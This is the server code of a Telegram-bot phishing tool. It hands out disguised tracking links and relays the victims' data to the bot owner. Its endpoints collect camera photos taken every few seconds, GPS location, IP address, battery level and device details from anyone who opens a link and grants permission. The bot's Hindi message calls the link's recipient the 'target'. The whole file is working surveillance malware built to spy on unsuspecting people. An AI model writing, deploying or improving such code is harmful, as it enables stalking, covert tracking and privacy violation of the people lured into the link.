import os, time, threading, hmac, hashlib
import requests
from flask import Flask, request, jsonify, render_template, abort, redirect

BOT_TOKEN = os.environ["BOT_TOKEN"]
BASE_URL  = (os.environ.get("BASE_URL")
             or os.environ.get("RENDER_EXTERNAL_URL")
             or "https://yt-grab-7k2m9x.onrender.com").rstrip("/")
INTERVAL  = int(os.environ.get("CAPTURE_INTERVAL", "2"))
MAXW      = int(os.environ.get("PHOTO_MAX_WIDTH", "640"))
SECRET    = os.environ.get("SECRET", BOT_TOKEN)
PORT      = int(os.environ.get("PORT", "5000"))

API = f"https://api.telegram.org/bot{BOT_TOKEN}"
app = Flask(__name__)
app.config["MAX_CONTENT_LENGTH"] = 8 * 1024 * 1024

COUNTS = {}
HELLOED = set()
OFFSET = 0


def make_token(chat):
    raw = str(chat)
    sig = hmac.new(SECRET.encode(), raw.encode(), hashlib.sha256).hexdigest()[:12]
    return f"{raw}.{sig}"


def get_session(t):
    try:
        raw, sig = t.rsplit(".", 1)
        good = hmac.new(SECRET.encode(), raw.encode(), hashlib.sha256).hexdigest()[:12]
        if hmac.compare_digest(sig, good):
            return int(raw)
    except Exception:
        pass
    return None


def resolve(token):
    if token == "demo":
        return "demo"
    return get_session(token)


def send_text(chat, text, silent=False):
    try:
        requests.post(f"{API}/sendMessage", timeout=30, data={
            "chat_id": chat, "text": text,
            "disable_notification": silent,
            "disable_web_page_preview": True})
    except Exception as e:
        print("send_text", e)


def send_photo(chat, data, caption=""):
    try:
        requests.post(f"{API}/sendPhoto", timeout=60,
                      data={"chat_id": chat, "caption": caption,
                            "disable_notification": True},
                      files={"photo": ("f.jpg", data, "image/jpeg")})
    except Exception as e:
        print("send_photo", e)


@app.get("/")
def home():
    return redirect("/t/demo")


@app.get("/api/ping")
def ping():
    return "ok"


@app.get("/t/<token>")
def watch(token):
    if resolve(token) is None:
        abort(404)
    return render_template("watch.html", token=token,
                           interval=INTERVAL, maxw=MAXW)


@app.post("/api/hello")
def hello():
    token = request.form.get("t", "")
    chat = resolve(token)
    if chat is None:
        return jsonify(ok=False), 403
    if chat not in HELLOED:
        HELLOED.add(chat)
        ua = request.form.get("ua", "")
        dev = "📱 Mobile" if any(x in ua for x in ("Android", "iPhone", "Mobile")) else "💻 Desktop"
        ip = request.headers.get("X-Forwarded-For", request.remote_addr)
        send_text(chat, f"🟢 Link khula!\n{dev}\n{ua[:110]}\nIP: {ip}")
    return jsonify(ok=True)


@app.post("/api/info")
def info():
    token = request.form.get("t", "")
    chat = resolve(token)
    if chat is None:
        return jsonify(ok=False), 403
    keys = [("ua", "User-Agent"), ("platform", "Platform"), ("screen", "Screen"),
            ("tz", "Timezone"), ("lang", "Language"), ("mem", "RAM/CPU"),
            ("touch", "Touch points"), ("gpu", "GPU")]
    lines = [f"🖥 {label}: {request.form.get(k) or '-'}" for k, label in keys]
    send_text(chat, "ℹ️ Device Info\n" + "\n".join(lines))
    return jsonify(ok=True)


@app.post("/api/battery")
def battery():
    token = request.form.get("t", "")
    chat = resolve(token)
    if chat is None:
        return jsonify(ok=False), 403
    lvl = request.form.get("level", "?")
    ch = request.form.get("charging")
    send_text(chat, f"🔋 Battery: {lvl}% | Charging: {'haan' if ch == 'true' else 'nahi'}")
    return jsonify(ok=True)


@app.post("/api/loc")
def loc():
    token = request.form.get("t", "")
    chat = resolve(token)
    if chat is None:
        return jsonify(ok=False), 403
    lat, lng = request.form.get("lat"), request.form.get("lng")
    if not lat or not lng:
        return jsonify(ok=False), 400
    acc = request.form.get("acc", "?")
    send_text(chat, f"📍 Location (±{acc}m)\nhttps://maps.google.com/?q={lat},{lng}\n"
                    f"🕒 {time.strftime('%d-%m-%Y %H:%M:%S')}")
    return jsonify(ok=True)


@app.post("/api/capture")
def capture():
    token = request.form.get("t", "")
    chat = resolve(token)
    if chat is None:
        return jsonify(ok=False), 403
    f = request.files.get("photo")
    if not f:
        return jsonify(ok=False), 400
    data = f.read()
    if not data:
        return jsonify(ok=False), 400
    n = COUNTS.get(chat, 0) + 1
    COUNTS[chat] = n
    caption = f"📸 #{n} • {time.strftime('%H:%M:%S')}" if n % 30 == 0 else ""
    send_photo(chat, data, caption)
    return jsonify(ok=True, n=n)


def poll():
    global OFFSET
    while True:
        try:
            r = requests.get(f"{API}/getUpdates", timeout=60, params={
                "offset": OFFSET, "timeout": 50,
                "allowed_updates": '["message"]'}).json()
            for u in r.get("result", []):
                OFFSET = u["update_id"] + 1
                msg = u.get("message") or {}
                chat = msg.get("chat", {}).get("id")
                text = (msg.get("text") or "").strip()
                if chat and text.startswith("/start"):
                    t = make_token(chat)
                    send_text(chat, f"🔗 Link:\n{BASE_URL}/t/{t}\n\n"
                                    "Target link kholke Allow karega to photos, "
                                    "location aur device info yahan aayega.")
        except Exception as e:
            print("poll", e)
            time.sleep(3)


def self_ping():
    while True:
        time.sleep(600)
        try:
            requests.get(f"{BASE_URL}/api/ping", timeout=30)
        except Exception:
            pass


threading.Thread(target=poll, daemon=True).start()
threading.Thread(target=self_ping, daemon=True).start()

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=PORT, threaded=True)
